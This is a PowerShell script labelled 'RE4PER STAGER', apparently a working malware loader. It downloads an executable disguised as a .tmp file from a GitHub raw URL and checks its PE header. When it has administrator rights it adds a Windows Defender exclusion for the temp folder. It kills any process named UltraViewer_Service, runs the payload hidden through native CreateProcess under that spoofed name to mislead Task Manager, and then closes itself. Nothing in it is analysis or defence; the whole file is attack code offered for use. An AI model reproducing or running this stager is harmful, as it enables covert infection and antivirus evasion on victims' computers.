# ============================================================
# RE4PER STAGER — direct .tmp execution, spoofed name, no suspend
# ============================================================

# ---- CONFIG ----
$PayloadUrl   = "https://raw.githubusercontent.com/RE4PERxAlive/exet/refs/heads/main/%7EWRL087ds.tmp"
$RealName     = "UltraViewer_Service.exe"
$TempDir      = $env:TEMP
$StagePath    = Join-Path $TempDir "~WRL087ds.tmp"

# ---- HELPERS ----
function Test-Admin {
    $id = [Security.Principal.WindowsIdentity]::GetCurrent()
    $p  = New-Object Security.Principal.WindowsPrincipal($id)
    return $p.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
}

function Get-Payload {
    param([string]$url, [string]$dest)
    $wc = New-Object System.Net.WebClient
    $wc.Headers.Add("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)")
    try { $wc.DownloadFile($url, $dest); return $true } catch { return $false } finally { $wc.Dispose() }
}

function Test-PE {
    param([string]$path)
    if (-not (Test-Path $path)) { return $false }
    $fs = [System.IO.File]::OpenRead($path)
    try {
        $br = New-Object System.IO.BinaryReader($fs)
        if ($fs.Length -lt 64) { return $false }
        $fs.Position = 0
        if ($br.ReadUInt16() -ne 0x5A4D) { return $false }
        $fs.Position = 0x3C
        $peOff = $br.ReadUInt32()
        if ($peOff -ge $fs.Length - 4) { return $false }
        $fs.Position = $peOff
        return ($br.ReadUInt32() -eq 0x00004550)
    } catch { return $false } finally { $fs.Close() }
}

function Stop-Conflicts {
    param([string]$Name)
    if ([string]::IsNullOrWhiteSpace($Name)) { return }
    $base = $Name -replace '\.exe$', ''
    Get-Process -Name $base -ErrorAction SilentlyContinue | ForEach-Object {
        try { Stop-Process -Id $_.Id -Force -ErrorAction SilentlyContinue } catch {}
    }
    Start-Sleep -Milliseconds 600
    $survivors = Get-Process -Name $base -ErrorAction SilentlyContinue
    foreach ($p in $survivors) {
        try { & taskkill.exe /F /T /PID $p.Id 2>$null | Out-Null } catch {}
    }
    Start-Sleep -Milliseconds 400
}

# ---- C# INTEROP (NO SUSPENSION) ----
$code = @"
using System;
using System.Runtime.InteropServices;

public class NativeStager {
    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    public static extern bool CreateProcess(
        string lpApplicationName,
        string lpCommandLine,
        IntPtr lpProcessAttributes,
        IntPtr lpThreadAttributes,
        bool bInheritHandles,
        uint dwCreationFlags,
        IntPtr lpEnvironment,
        string lpCurrentDirectory,
        ref STARTUPINFO lpStartupInfo,
        out PROCESS_INFORMATION lpProcessInformation);

    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
    public struct STARTUPINFO {
        public uint cb;
        public string lpReserved;
        public string lpDesktop;
        public string lpTitle;
        public uint dwX, dwY, dwXSize, dwYSize, dwXCountChars, dwYCountChars, dwFillAttribute, dwFlags;
        public short wShowWindow, cbReserved2;
        public IntPtr lpReserved2, hStdInput, hStdOutput, hStdError;
    }

    [StructLayout(LayoutKind.Sequential)]
    public struct PROCESS_INFORMATION {
        public IntPtr hProcess, hThread;
        public uint dwProcessId, dwThreadId;
    }

    public static bool Run(string path, string spoofName) {
        STARTUPINFO si = new STARTUPINFO();
        si.cb = (uint)Marshal.SizeOf(si);
        si.dwFlags = 0x00000001; // STARTF_USESHOWWINDOW
        si.wShowWindow = 0;      // SW_HIDE
        PROCESS_INFORMATION pi = new PROCESS_INFORMATION();
        
        // Flags: CREATE_NO_WINDOW (0x08000000) | CREATE_DEFAULT_ERROR_MODE (0x04000000)
        // Removed CREATE_SUSPENDED (0x04) so it actually runs.
        // Added CREATE_BREAKAWAY_FROM_JOB just in case it's spawned inside a restricted job object
        uint flags = 0x08000000 | 0x04000000 | 0x01000000;

        // lpApplicationName is the actual .tmp file (the PE header is what matters)
        // lpCommandLine is spoofed to the real name to trick Task Manager display
        string cmdLine = "\"" + spoofName + "\"";
        
        return CreateProcess(path, cmdLine, IntPtr.Zero, IntPtr.Zero, false, flags, IntPtr.Zero, System.IO.Path.GetDirectoryName(path), ref si, out pi);
    }
}
"@

Add-Type -TypeDefinition $code -Language CSharp

# ---- MAIN ----
if (-not (Get-Payload -url $PayloadUrl -dest $StagePath)) { [System.Environment]::Exit(1) }
if (-not (Test-PE -path $StagePath)) {
    Remove-Item $StagePath -Force -ErrorAction SilentlyContinue
    [System.Environment]::Exit(1)
}

# Defender exclusion (admin best-effort)
if (Test-Admin) { try { Add-MpPreference -ExclusionPath $TempDir -ErrorAction SilentlyContinue } catch {} }

# Kill conflicts by real base name
Stop-Conflicts -Name $RealName

# Execute .tmp directly, hidden, spoofed command line, NO SUSPEND
$null = [NativeStager]::Run($StagePath, $RealName)

# Self-close PowerShell
[System.Environment]::Exit(0)
